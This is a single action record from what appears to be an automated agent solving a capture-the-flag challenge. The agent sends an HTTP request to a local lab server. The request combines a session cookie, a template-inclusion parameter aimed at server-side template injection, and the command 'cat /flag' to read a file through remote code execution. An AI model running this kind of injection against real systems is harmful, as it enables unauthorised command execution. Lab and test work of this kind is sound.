# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若200且含flag则成功；若500则测试{%set%}拼接或结束当前子任务输出否定结论","directly_call_identifier":"trigger_request_args_include_ssti","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","https":"auto","keyword":"flag","method":"GET","query-params":"error_type=images/rce_request_args.html\u0026cmd=cat /flag","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"identifier":"trigger_request_args_include","next_movements":[{"id":"ssti_sandbox_bypass_deep","op":"done"}]}
```

